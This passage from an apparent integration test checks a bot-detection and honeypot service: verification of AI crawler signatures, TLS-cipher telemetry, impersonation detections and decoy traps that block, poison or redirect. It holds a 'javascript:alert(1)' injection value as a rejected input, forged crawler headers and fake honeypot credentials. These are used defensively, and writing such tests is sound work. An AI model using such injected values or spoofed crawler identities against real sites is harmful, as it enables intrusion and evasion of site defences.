            "TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256",
        ])
        non_browser_ciphers = ":".join([
            "TLS_AES_256_GCM_SHA384", "TLS_CHACHA20_POLY1305_SHA256",
            "TLS_AES_128_GCM_SHA256", "TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA",
            "TLS_RSA_WITH_AES_128_CBC_SHA", "TLS_RSA_WITH_AES_256_CBC_SHA",
            "TLS_RSA_WITH_AES_128_GCM_SHA256",
        ])
        telemetry_headers = {
            "User-Agent": clean_browser_ua,
            "Host": "klyro.test",
            "Accept": "text/html",
            "Sec-CH-UA": '"Chromium";v="131", "Google Chrome";v="131"',
            "X-Klyro-Edge-Token": "smoke-edge-telemetry-secret",
            "X-Klyro-TLS-Ciphers": browser_ciphers,
        }
        status, page, _ = raw_request(base, "/", headers=telemetry_headers)
        assert status == 200 and "Klyro | Play and create worlds" in page, status
        for _ in range(2):
            status, page, _ = raw_request(base, "/", headers={
                **telemetry_headers, "X-Klyro-TLS-Ciphers": non_browser_ciphers,
            })
            assert status == 200, status
        second_ciphers = "TLS_AES_128_GCM_SHA256:TLS_RSA_WITH_AES_256_GCM_SHA384"
        status, page, _ = raw_request(base, "/", headers={
            **telemetry_headers, "X-Klyro-TLS-Ciphers": second_ciphers,
        })
        assert status == 200, status
        status, page, _ = raw_request(base, "/", headers={
            **telemetry_headers,
            "X-Klyro-Edge-Token": "wrong-secret",
            "X-Klyro-TLS-Ciphers": non_browser_ciphers,
        })
        assert status == 200, status

        status, payload = request(
            base, "/api/v1/admin/verified-agents/handshakes?period=24h", token=tokens[0]
        )
        assert status == 200, (status, payload)
        assert payload["period"] == "24h" and payload["telemetryEnabled"] is True, payload
        assert payload["browserClaimedNonBrowser"] >= 3, payload
        by_handshake = {item["handshake"]: item for item in payload["handshakes"]}
        first_handshake = by_handshake.get(non_browser_ciphers)
        assert first_handshake is not None, payload
        assert first_handshake["requests"] == 2, first_handshake
        assert first_handshake["distinctAddresses"] == 1, first_handshake
        assert first_handshake["fingerprint"] and first_handshake["lastSeenAt"], first_handshake
        assert second_ciphers in by_handshake, payload
        assert browser_ciphers not in by_handshake, payload
        status, payload = request(base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0])
        assert status == 200, (status, payload)
        handshake_rows = [item for item in payload["requests"]
                          if item.get("handshakeClass") == "non_browser"]
        assert len(handshake_rows) >= 3, payload["requests"]
        assert all(item["flags"] == [] and item["score"] == 0 for item in handshake_rows), handshake_rows

        # Trust report: overview, agents, and filtered detections.
        status, payload = request(
            base, "/api/v1/admin/verified-agents/overview?period=24h", token=tokens[0]
        )
        assert status == 200, (status, payload)
        assert payload["period"] == "24h" and payload["since"], payload
        assert payload["claimed"] == (
            payload["proven"] + payload["unproven"] + payload["forged"]
        ), payload
        assert payload["proven"] >= 3, payload
        assert payload["forged"] >= 3, payload
        assert payload["impersonationAttempts"] == payload["forged"], payload
        assert payload["detectionsPath"].startswith(
            "/api/v1/admin/verified-agents/detections?period=24h&verdict=agent_impersonation"
        ), payload
        ranking = {item["agent"]: item for item in payload["ranking"]}
        assert ranking["GPTBot"]["proven"] >= 1 and ranking["GPTBot"]["forged"] >= 1, ranking
        assert ranking["ChatGPT-User"]["proven"] >= 1, ranking
        assert ranking["ChatGPT-User"]["forged"] >= 1, ranking
        assert ranking["Claude-User"]["proven"] >= 1, ranking
        assert ranking["ClaudeBot"]["forged"] >= 1, ranking

        status, payload = request(
            base, "/api/v1/admin/verified-agents/agents?period=24h", token=tokens[0]
        )
        assert status == 200, (status, payload)
        agents = {item["agent"]: item for item in payload["agents"]}
        gpt_report = agents["GPTBot"]
        assert gpt_report["category"] == "ai_training", gpt_report
        assert gpt_report["strongestProof"] == "signature", gpt_report
        assert gpt_report["proven"] + gpt_report["unproven"] + gpt_report["forged"] == (
            gpt_report["claimed"]
        ), gpt_report
        assert gpt_report["forged"] >= 1, gpt_report
        assert "agent=GPTBot" in gpt_report["detectionsPath"], gpt_report
        chatgpt_report = agents["ChatGPT-User"]
        assert chatgpt_report["category"] == "assistant", chatgpt_report
        assert chatgpt_report["strongestProof"] == "signature", chatgpt_report
        assert chatgpt_report["delegated"] is True and chatgpt_report["forged"] >= 1, chatgpt_report
        claude_user_report = agents["Claude-User"]
        assert claude_user_report["category"] == "assistant", claude_user_report
        assert claude_user_report["strongestProof"] == "signature", claude_user_report
        assert agents["ClaudeBot"]["strongestProof"] == "none", agents["ClaudeBot"]
        assert payload["rangeStatus"] in ("ok", "degraded", "unavailable"), payload

        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=GPTBot&verdict=agent_impersonation",
            token=tokens[0],
        )
        assert status == 200, (status, payload)
        assert len(payload["detections"]) >= 1, payload
        for detection in payload["detections"]:
            assert detection["agent"] == "GPTBot", detection
            assert detection["verdict"] == "agent_impersonation", detection
            assert detection["score"] >= 85, detection
            assert detection["category"] == "ai_training", detection
            assert "agent_proof_failed" in detection["flags"], detection
        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=GPTBot&verdict=verified_crawler",
            token=tokens[0],
        )
        assert status == 200, (status, payload)
        assert any(item["proofMethod"] == "signature" and item["delegated"] is False
                   for item in payload["detections"]), payload["detections"]
        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=ChatGPT-User",
            token=tokens[0],
        )
        assert any(item["proofMethod"] == "delegated" and item["delegated"] is True
                   and item["verdict"] == "verified_crawler"
                   for item in payload["detections"]), payload["detections"]

        # Enforcement exceptions: verified agents pass by category only.
        status, payload = request(base, "/api/v1/admin/edge/config", "PUT", {
            "mode": "enforce", "protectedPaths": ["/compare"],
            "agentExceptions": ["ai_training"],
        }, tokens[0])
        assert status == 200 and payload["agentExceptions"] == ["ai_training"], (status, payload)
        status, page, _ = raw_request(base, "/compare", headers=valid_signed)
        assert status == 200 and "Roblox vs Klyro" in page, (status, page)
        fresh_poppy = make_poppy_headers(
            root_path, "root-es256", delegated_path, delegated_jwk, poppy_client,
            chatgpt_user_ua, "https://klyro.test/compare",
        )
        status, body, _ = raw_request(base, "/compare", headers=fresh_poppy)
        assert status == 403 and "Verification required" in body, (status, body)
        status, body, _ = raw_request(base, "/compare", headers=forged_signed)
        assert status == 403 and "Verification required" in body, (status, body)
        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=GPTBot&verdict=verified_crawler",
            token=tokens[0],
        )
        assert any(item["path"] == "/compare" and item["action"] == "allow"
                   and item["proofMethod"] == "signature"
                   for item in payload["detections"]), payload["detections"]
        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=GPTBot&verdict=agent_impersonation",
            token=tokens[0],
        )
        assert any(item["path"] == "/compare" and item["action"] == "blocked"
                   and item["mode"] == "enforce"
                   for item in payload["detections"]), payload["detections"]
        status, payload = request(
            base,
            "/api/v1/admin/verified-agents/detections?period=24h&agent=ChatGPT-User",
            token=tokens[0],
        )
        assert any(item["path"] == "/compare" and item["action"] == "blocked"
                   and item["proofMethod"] == "delegated"
                   and item["verdict"] == "verified_crawler"
                   for item in payload["detections"]), payload["detections"]
        status, payload = request(base, "/api/v1/admin/edge/config", "PUT", {
            "mode": "monitor", "protectedPaths": [], "agentExceptions": [],
        }, tokens[0])
        assert status == 200 and payload["agentExceptions"] == [], (status, payload)

        # A published-range check runs in the worker when ranges exist for an agent.
        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            admin_db.execute(
                "INSERT OR IGNORE INTO agent_ranges(agent, cidr, source_url, updated_at) "
                "VALUES(?, ?, '', ?)",
                ("Bingbot", "203.0.113.0/24", "2026-01-01T00:00:00.000Z"),
            )
            admin_db.commit()
        fake_bingbot_ua = (
            "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)"
        )
        status, body, _ = raw_request(base, "/robots.txt", headers={"User-Agent": fake_bingbot_ua})
        assert status == 200, (status, body)
        bing_forged = []
        for _ in range(80):
            status, payload = request(
                base,
                "/api/v1/admin/verified-agents/detections?period=24h&agent=Bingbot",
                token=tokens[0],
            )
            bing_forged = [item for item in payload["detections"]
                           if item["verdict"] == "agent_impersonation"]
            if bing_forged:
                break
            time.sleep(0.1)
        assert bing_forged, payload
        assert bing_forged[0]["proofMethod"] == "", bing_forged[0]
        assert bing_forged[0]["score"] >= 85, bing_forged[0]

        # Decoy links (honeypots): hosting, actions, limits, measurement.
        status, payload = request(base, "/api/v1/admin/decoys")
        assert status == 401, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoys", token=tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-domains", token=tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, "/api/v1")
        assert payload["decoys"]["list"] == "/api/v1/admin/decoys", payload
        assert payload["decoys"]["metrics"] == "/api/v1/admin/endpoint-metrics", payload
        assert payload["decoys"]["detectionContext"] == "/api/v1/admin/decoy-detections/:id/context", payload
        assert payload["decoyDelivery"] == "/api/v1/decoy-deliveries", payload
        assert payload["detections"] == "/api/v1/detections", payload
        assert payload["detect"] == "/api/v1/detect", payload
        assert payload["domains"] == "/api/v1/domains", payload
        assert payload["validateKey"] == "/api/v1/auth/validate-key", payload
        assert payload["automation"]["connection"] == "/api/automation/v1/connection", payload
        assert payload["automation"]["detections"] == "/api/automation/v1/detections", payload
        assert payload["admin"] == "/admin", payload

        status, payload = request(base, "/api/v1/admin/properties", "POST", {"name": "Main site"}, tokens[1])
        assert status == 403, (status, payload)
        status, prop = request(base, "/api/v1/admin/properties", "POST", {"name": "Main site"}, tokens[0])
        assert status == 201 and prop["name"] == "Main site", (status, prop)
        property_id = prop["id"]
        status, payload = request(base, "/api/v1/admin/properties", token=tokens[0])
        assert status == 200 and payload["total"] == 1 and payload["items"][0]["id"] == property_id, payload

        # Custom domains: create, pending, verify, delete.
        status, payload = request(base, "/api/v1/admin/decoy-domains", "POST",
                                  {"domain": "decoy.klyro.test"}, tokens[0])
        assert status == 201, (status, payload)
        domain = payload
        assert domain["domain"] == "decoy.klyro.test" and domain["verified"] is False and domain["status"] == "pending", domain
        records = {record["type"]: record for record in domain["dns_records"]}
        assert records["CNAME"]["value"] == "klyro.test", domain["dns_records"]
        assert records["TXT"]["name"] == "_klyro.decoy.klyro.test", domain["dns_records"]
        assert records["TXT"]["value"] == domain["verification_token"], domain["dns_records"]
        status, payload = request(base, "/api/v1/admin/decoy-domains", "POST",
                                  {"domain": "decoy.klyro.test"}, tokens[0])
        assert status == 409, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-domains", "POST",
                                  {"domain": "klyro.test"}, tokens[0])
        assert status == 400, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-domains", "POST",
                                  {"domain": "https://bad.example/x"}, tokens[0])
        assert status == 400, (status, payload)
        status, pending = request(base, "/api/v1/admin/decoy-domains", "POST",
                                  {"domain": "pending.klyro.test", "record_type": "A"}, tokens[0])
        assert status == 201 and pending["record_type"] == "A" and pending["dns_records"][0]["type"] == "A", (status, pending)
        status, payload = request(base, f"/api/v1/admin/decoy-domains/{pending['id']}/verify", "POST", {}, tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoy-domains/{domain['id']}/verify", "POST", {}, tokens[0])
        assert status == 400 and "_klyro.decoy.klyro.test" in payload["error"] and domain["verification_token"] in payload["error"], (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoy-domains/{domain['id']}/verify", "POST",
                                  {"dns_record": "wrong-token"}, tokens[0])
        assert status == 400, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoy-domains/{domain['id']}/verify", "POST",
                                  {"dns_record": domain["verification_token"]}, tokens[0])
        assert status == 200 and payload["verified"] is True and payload["status"] == "verified" and payload["verified_at"], (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-domains", token=tokens[0])
        assert status == 200 and payload["total"] == 2, payload

        # Create validation and the first shared decoy.
        status, payload = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Read only test", "path": "/x", "activity": {"recorded_trap_accesses": 5},
        }, tokens[0])
        assert status == 400, (status, payload)
        for bad_body in (
            {"name": "Bad action", "path": "/x", "trigger_action": "drop"},
            {"name": "Bad path", "path": "admin/backup.zip"},
            {"name": "Bad type", "path": "/x", "decoy_type": "bad"},
            {"name": "Bad methods", "path": "/x", "decoy_type": "endpoint", "allowed_methods": ["TRACE"]},
            {"name": "Bad methods type", "path": "/x", "decoy_type": "endpoint", "allowed_methods": "POST"},
            {"name": "Bad capture", "path": "/x", "decoy_type": "endpoint", "capture_body": "yes"},
            {"name": "Bad content type", "path": "/x", "decoy_type": "endpoint", "expected_content_type": "text/plain"},
            {"name": "Bad limit", "path": "/x", "click_limit": 0},
            {"name": "Bad limit", "path": "/x", "click_limit": 1000001},
            {"name": "Bad expiry", "path": "/x", "expires_at": "2020-01-01T00:00:00Z"},
            {"name": "Bad poison", "path": "/x", "poison_content": "{not json"},
            {"name": "Bad redirect", "path": "/x", "redirect_url": "javascript:alert(1)"},
            {"name": "", "path": "/x"},
            {"name": "No path"},
            {"name": "Bad domain", "path": "/x", "custom_domain_id": pending["id"]},
        ):
            status, payload = request(base, "/api/v1/admin/decoys", "POST", bad_body, tokens[0])
            assert status == 400, (bad_body, status, payload)
        status, main_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Admin Backup Trap",
            "path": "/admin/backup.zip",
            "trigger_action": "log",
            "description": "Placed in robots.txt to catch bots.",
            "property_id": property_id,
        }, tokens[0])
        assert status == 201, (status, main_decoy)
        main_id = main_decoy["id"]
        main_code = main_decoy["short_code"]
        assert len(main_code) == 8 and main_code == main_code.lower(), main_decoy
        assert main_decoy["hosting"] == "shared" and main_decoy["custom_domain"] is None, main_decoy
        assert main_decoy["url"] == f"https://{main_code}.d.klyro.test/admin/backup.zip", main_decoy
        assert main_decoy["state"] == "live" and main_decoy["is_active"] is True, main_decoy
        assert main_decoy["resume_clears"] == [] and main_decoy["clearance"] == "detection_only", main_decoy
        assert main_decoy["clicks_count"] == 0 and main_decoy["activity"]["access_counts_status"] == "unavailable", main_decoy
        assert main_decoy["activity"]["recorded_trap_accesses"] is None, main_decoy
        assert main_decoy["property_id"] == property_id, main_decoy

        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", token=tokens[0])
        assert status == 200, (status, payload)
        activity = payload["activity"]
        assert activity["access_counts_status"] == "available", activity
        assert activity["recorded_trap_accesses"] == 0 and activity["recorded_test_accesses"] == 0 and activity["recorded_owner_accesses"] == 0, activity
        assert activity["exposure_status"] == "unknown" and activity["trap_containing_responses"] is None, activity
        assert activity["count_basis"] == "retained_detection_records", activity
        assert activity["enforcement_status"] == "not_attributed" and activity["access_rate"] is None, activity
        assert activity["confirmed_enforcement_outcomes"] is None, activity
        assert "unlinked_accesses" not in activity, activity

        main_host = f"{main_code}.d.klyro.test"
        decoy_headers = {"Host": main_host, "User-Agent": "smoke-decoy-scanner/1.0"}

        # A shared-domain decoy answers on any path under its subdomain.
        status, body, _ = raw_request(base, "/admin/backup.zip", headers=decoy_headers)
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_request(base, "/anything/else?token=secret", headers=decoy_headers)
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_request(base, "/robots.txt", headers=decoy_headers)
        assert status == 200, (status, body)
        status, body, _ = raw_request(base, "/not-listed", headers={
            "Host": "ffffffff.d.klyro.test", "User-Agent": "smoke-decoy-scanner/1.0",
        })
        assert status == 404, (status, body)
        status, body, _ = raw_request(base, "/", headers={"Host": "ffffffff.d.klyro.test"})
        assert status == 404 and "Klyro |" not in body, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", token=tokens[0])
        assert payload["clicks_count"] == 3, payload
        assert payload["activity"]["recorded_trap_accesses"] == 3, payload["activity"]
        assert payload["activity"]["exposure_status"] == "unknown", payload["activity"]
        status, detections = request(base, f"/api/v1/admin/decoys/{main_id}/detections", token=tokens[0])
        assert status == 200 and detections["total"] == 3, detections
        assert [item["arrival"] for item in detections["items"]] == ["host_probe", "unlinked", "unlinked"], detections["items"]
        for item in detections["items"]:
            assert item["kind"] == "access" and item["decoy_id"] == main_id, item
            assert item["decoy_name"] == "Admin Backup Trap" and item["host"] == main_host, item
            assert item["ip_hash"] and "ip" not in item, item
            assert item["user_agent"] == "smoke-decoy-scanner/1.0", item
            assert "token=secret" not in item["path"], item
        assert detections["items"][1]["path"] == "/anything/else", detections["items"][1]

        # Tests need admin auth. Owner visits count toward clicks_count; tests do not.
        status, body, _ = raw_request(base, "/admin/backup.zip", headers={
            **decoy_headers, "Authorization": "Bearer " + tokens[0], "X-Klyro-Decoy-Test": "1",
        })
        assert status == 200, (status, body)
        status, body, _ = raw_request(base, "/admin/backup.zip", headers={
            **decoy_headers, "Authorization": "Bearer " + tokens[0],
        })
        assert status == 200, (status, body)
        status, body, _ = raw_request(base, "/admin/backup.zip", headers={
            **decoy_headers, "X-Klyro-Decoy-Test": "1",
        })
        assert status == 200, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", token=tokens[0])
        activity = payload["activity"]
        assert activity["recorded_trap_accesses"] == 4, activity
        assert activity["recorded_test_accesses"] == 1 and activity["recorded_owner_accesses"] == 1, activity
        assert payload["clicks_count"] == 5, payload
        status, detections = request(base, f"/api/v1/admin/decoys/{main_id}/detections?kind=test", token=tokens[0])
        assert status == 200 and detections["total"] == 1 and detections["items"][0]["kind"] == "test", detections
        status, detections = request(base, f"/api/v1/admin/decoys/{main_id}/detections?kind=owner", token=tokens[0])
        assert status == 200 and detections["total"] == 1 and detections["items"][0]["kind"] == "owner", detections
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}/detections?kind=bad", token=tokens[0])
        assert status == 400, (status, payload)

        # Trigger actions: block, poison, redirect (with and without a target).
        status, block_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Block Trap", "path": "/admin.php", "trigger_action": "block",
        }, tokens[0])
        assert status == 201, (status, block_decoy)
        status, body, _ = raw_request(base, "/admin.php", headers={
            "Host": f"{block_decoy['short_code']}.d.klyro.test", "User-Agent": "smoke-decoy-scanner/1.0",
        })
        assert status == 403 and json.loads(body) == {"error": "access forbidden"}, (status, body)

        poison_body = {"users": [{"email": "admin@fake.com", "password": "honeypot123"}]}
        status, poison_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Poison Trap", "path": "/api/admin/users", "trigger_action": "poison",
            "poison_content": poison_body,
        }, tokens[0])
        assert status == 201 and poison_decoy["poison_content"] == poison_body, (status, poison_decoy)
        status, body, _ = raw_request(base, "/api/admin/users", headers={
            "Host": f"{poison_decoy['short_code']}.d.klyro.test",
        })
        assert status == 200 and json.loads(body) == poison_body, (status, body)
        status, generic_poison = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Generic Poison", "path": "/api/debug", "trigger_action": "poison",
        }, tokens[0])
        assert status == 201, (status, generic_poison)
        status, body, _ = raw_request(base, "/api/debug", headers={
            "Host": f"{generic_poison['short_code']}.d.klyro.test",
        })
        generic = json.loads(body)
        assert status == 200 and generic["status"] == "success" and generic["data"] == [], (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{generic_poison['id']}", "PATCH",
                                  {"poison_content": '{"status":"success","data":[{"id":1}]}'}, tokens[0])
        assert status == 200 and payload["poison_content"] == {"status": "success", "data": [{"id": 1}]}, (status, payload)

        status, redirect_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Redirect Trap", "path": "/legal", "trigger_action": "redirect",
            "redirect_url": "https://example.com/legal",
        }, tokens[0])
        assert status == 201, (status, redirect_decoy)
        status, body, headers_out = http_raw(port, "GET", "/anything", headers={
            "Host": f"{redirect_decoy['short_code']}.d.klyro.test", "User-Agent": "smoke-decoy-scanner/1.0",
        })
        assert status == 302 and headers_out.get("location") == "https://example.com/legal", (status, headers_out)
        status, redirect_empty = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Redirect Empty", "path": "/notice", "trigger_action": "redirect",
        }, tokens[0])
        assert status == 201, (status, redirect_empty)
        status, body, _ = raw_request(base, "/notice", headers={
            "Host": f"{redirect_empty['short_code']}.d.klyro.test",
        })
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)

        # Custom-domain decoys serve only on the verified domain at their exact path.
        status, custom_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Custom DB Trap", "path": "/backup/database.sql",
            "custom_domain_id": domain["id"], "description": "Custom domain trap",
        }, tokens[0])
        assert status == 201, (status, custom_decoy)
        custom_id = custom_decoy["id"]
        assert custom_decoy["hosting"] == "custom" and custom_decoy["custom_domain"] == "decoy.klyro.test", custom_decoy
        assert custom_decoy["url"] == "https://decoy.klyro.test/backup/database.sql", custom_decoy
        status, payload = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Duplicate custom", "path": "/backup/database.sql", "custom_domain_id": domain["id"],
        }, tokens[0])
        assert status == 400, (status, payload)
        status, body, _ = raw_request(base, "/backup/database.sql", headers={
            "Host": "decoy.klyro.test", "User-Agent": "smoke-decoy-scanner/1.0",
        })
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_request(base, "/other/path", headers={"Host": "decoy.klyro.test"})
        assert status == 404, (status, body)
        status, body, _ = raw_request(base, "/", headers={"Host": "decoy.klyro.test"})
        assert status == 404 and "Klyro |" not in body, (status, body)
        status, detections = request(base, f"/api/v1/admin/decoys/{custom_id}/detections", token=tokens[0])
        assert detections["total"] == 1 and detections["items"][0]["host"] == "decoy.klyro.test", detections
        assert detections["items"][0]["path"] == "/backup/database.sql", detections
        status, payload = request(base, f"/api/v1/admin/decoy-domains/{domain['id']}", "DELETE", token=tokens[0])
        assert status == 200 and payload["deleted"] is True, (status, payload)
        status, body, _ = raw_request(base, "/backup/database.sql", headers={"Host": "decoy.klyro.test"})
        assert status == 404, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{custom_id}", token=tokens[0])
        assert status == 200 and payload["hosting"] == "custom", (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoys/{custom_id}", "PATCH",
                                  {"custom_domain_id": None}, tokens[0])
        assert status == 200 and payload["hosting"] == "shared" and payload["custom_domain"] is None, (status, payload)
        status, body, _ = raw_request(base, "/backup/database.sql", headers={
            "Host": f"{payload['short_code']}.d.klyro.test",
        })
        assert status == 200, (status, body)

        # Pause and resume; pause leaves limits alone.
        status, pause_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Pause Trap", "path": "/pause-trap", "description": "pause test",
        }, tokens[0])
        assert status == 201, (status, pause_decoy)
        pause_host = f"{pause_decoy['short_code']}.d.klyro.test"
        status, payload = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}", "PATCH",
                                  {"is_active": False}, tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}", "PATCH",
                                  {"is_active": False}, tokens[0])
        assert status == 200 and payload["state"] == "paused" and payload["is_active"] is False, (status, payload)
        status, body, _ = raw_request(base, "/pause-trap", headers={"Host": pause_host})
        assert status == 404, (status, body)
        status, detections = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}/detections", token=tokens[0])
        assert detections["total"] == 0, detections
        status, payload = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}", "PATCH",
                                  {"is_active": True}, tokens[0])
        assert status == 200 and payload["state"] == "live" and payload["resume_clears"] == [], (status, payload)
        status, body, _ = raw_request(base, "/pause-trap", headers={"Host": pause_host})
        assert status == 200, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}", "PATCH",
                                  {"recorded_trap_accesses": 99}, tokens[0])
        assert status == 400, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoys/{pause_decoy['id']}", "PATCH",
                                  {"unknown_field": 1}, tokens[0])
        assert status == 400, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoys/999999", token=tokens[0])
        assert status == 404, (status, payload)

        # Click limit: the counted value refreshes about every 10 seconds.
        status, limit_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Limit Trap", "path": "/limit-trap", "click_limit": 2,
        }, tokens[0])
        assert status == 201 and limit_decoy["click_limit"] == 2, (status, limit_decoy)
        limit_host = f"{limit_decoy['short_code']}.d.klyro.test"
        for _ in range(2):
            status, body, _ = raw_request(base, "/limit-trap", headers={"Host": limit_host})
            assert status == 200, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{limit_decoy['id']}", token=tokens[0])
        assert payload["state"] == "click_limit_reached" and payload["clicks_count"] == 2, payload
        assert payload["is_active"] is False and payload["resume_clears"] == ["click_limit"], payload
        # The live trap stops after its cached click count refreshes.
        time.sleep(10.6)
        status, body, _ = raw_request(base, "/limit-trap", headers={"Host": limit_host})
        assert status == 404, (status, body)
        status, detections = request(base, f"/api/v1/admin/decoys/{limit_decoy['id']}/detections", token=tokens[0])
        assert detections["total"] == 2, detections
        status, payload = request(base, f"/api/v1/admin/decoys/{limit_decoy['id']}", "PATCH",
                                  {"is_active": True}, tokens[0])
        assert status == 200 and payload["state"] == "live" and payload["click_limit"] is None, (status, payload)
        assert payload["resume_clears"] == [], payload
        status, body, _ = raw_request(base, "/limit-trap", headers={"Host": limit_host})
        assert status == 200, (status, body)

        # Expiry: the trap stops at the timestamp, and resume clears it.
        expiry = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + 2))
        status, expiry_decoy = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Expiry Trap", "path": "/expiry-trap", "expires_at": expiry,
        }, tokens[0])
        assert status == 201 and expiry_decoy["state"] == "live", (status, expiry_decoy)
        expiry_host = f"{expiry_decoy['short_code']}.d.klyro.test"
        time.sleep(2.4)
        status, payload = request(base, f"/api/v1/admin/decoys/{expiry_decoy['id']}", token=tokens[0])
        assert payload["state"] == "expired" and payload["resume_clears"] == ["expires_at"], payload
        status, body, _ = raw_request(base, "/expiry-trap", headers={"Host": expiry_host})
        assert status == 404, (status, body)
        status, detections = request(base, f"/api/v1/admin/decoys/{expiry_decoy['id']}/detections", token=tokens[0])
        assert detections["total"] == 0, detections
        status, payload = request(base, f"/api/v1/admin/decoys/{expiry_decoy['id']}", "PATCH",
                                  {"is_active": True}, tokens[0])
        assert status == 200 and payload["state"] == "live" and payload["expires_at"] is None, (status, payload)
        status, body, _ = raw_request(base, "/expiry-trap", headers={"Host": expiry_host})
        assert status == 200, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{expiry_decoy['id']}", "PATCH",
                                  {"expires_at": "2021-01-01"}, tokens[0])
        assert status == 400, (status, payload)

        # Delivery measurement: API keys, authenticated receipts, producer checkpoints.
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {"events": [], "checkpoints": []})
        assert status == 401, (status, payload)
        status, payload = request(base, "/api/v1/admin/api-keys", "POST",
                                  {"name": "Bad key", "scopes": ["admin:all"], "property_id": property_id}, tokens[0])
        assert status == 400 and "Unsupported scope" in payload["error"], (status, payload)
        status, payload = request(base, "/api/v1/admin/api-keys", "POST",
                                  {"name": "Bad key", "scopes": ["decoy-delivery:write"]}, tokens[0])
        assert status == 400, (status, payload)
        status, key_created = request(base, "/api/v1/admin/api-keys", "POST",
                                      {"name": "Origin writer", "scopes": ["decoy-delivery:write"],
                                       "property_id": property_id, "expires_in": 30}, tokens[0])
        assert status == 201, (status, key_created)
        delivery_key = key_created["api_key"]
        assert delivery_key.startswith("sk_live_") and key_created["key_prefix"] == delivery_key[:16], key_created
        assert key_created["scopes"] == ["decoy-delivery:write"] and key_created["expires_at"], key_created
        status, payload = request(base, "/api/v1/admin/api-keys", token=tokens[0])
        listed_key = next(item for item in payload["items"] if item["id"] == key_created["id"])
        assert "api_key" not in listed_key and listed_key["key_prefix"] == key_created["key_prefix"], listed_key
        assert listed_key["revoked_at"] is None, listed_key

        now_iso = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "origin-writer-1",
            "coverage": ["origin_responses_only", "cache_serving_point"],
            "events": [
                {"id": "evt-smoke-0001", "decoy_id": main_id, "delivery_id": "dlv-smoke-0001", "occurred_at": now_iso},
                {"id": "evt-smoke-0002", "decoy_id": main_id, "delivery_id": "dlv-smoke-0002", "occurred_at": now_iso},
            ],
        }, token=delivery_key)
        assert status == 200 and payload["events_accepted"] == 2 and payload["events_deduplicated"] == 0, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "origin-writer-1",
            "events": [{"id": "evt-smoke-0001", "decoy_id": main_id, "delivery_id": "dlv-smoke-0001"}],
        }, token=delivery_key)
        assert status == 200 and payload["events_accepted"] == 0 and payload["events_deduplicated"] == 1, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "origin-writer-1",
            "events": [{"id": "evt-smoke-0003", "decoy_id": main_id, "delivery_id": "dlv-smoke-0003"},
                       {"id": "evt-smoke-0001", "decoy_id": main_id, "delivery_id": "dlv-smoke-0001"}],
        }, token=delivery_key)
        assert status == 200 and payload["events_accepted"] == 1 and payload["events_deduplicated"] == 1, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "origin-writer-2",
            "checkpoints": [{"id": "chk-smoke-0001", "offered": 5, "dropped_overflow": 1,
                             "dropped_stale": 2, "failed_flushes": 0}],
        }, token=delivery_key)
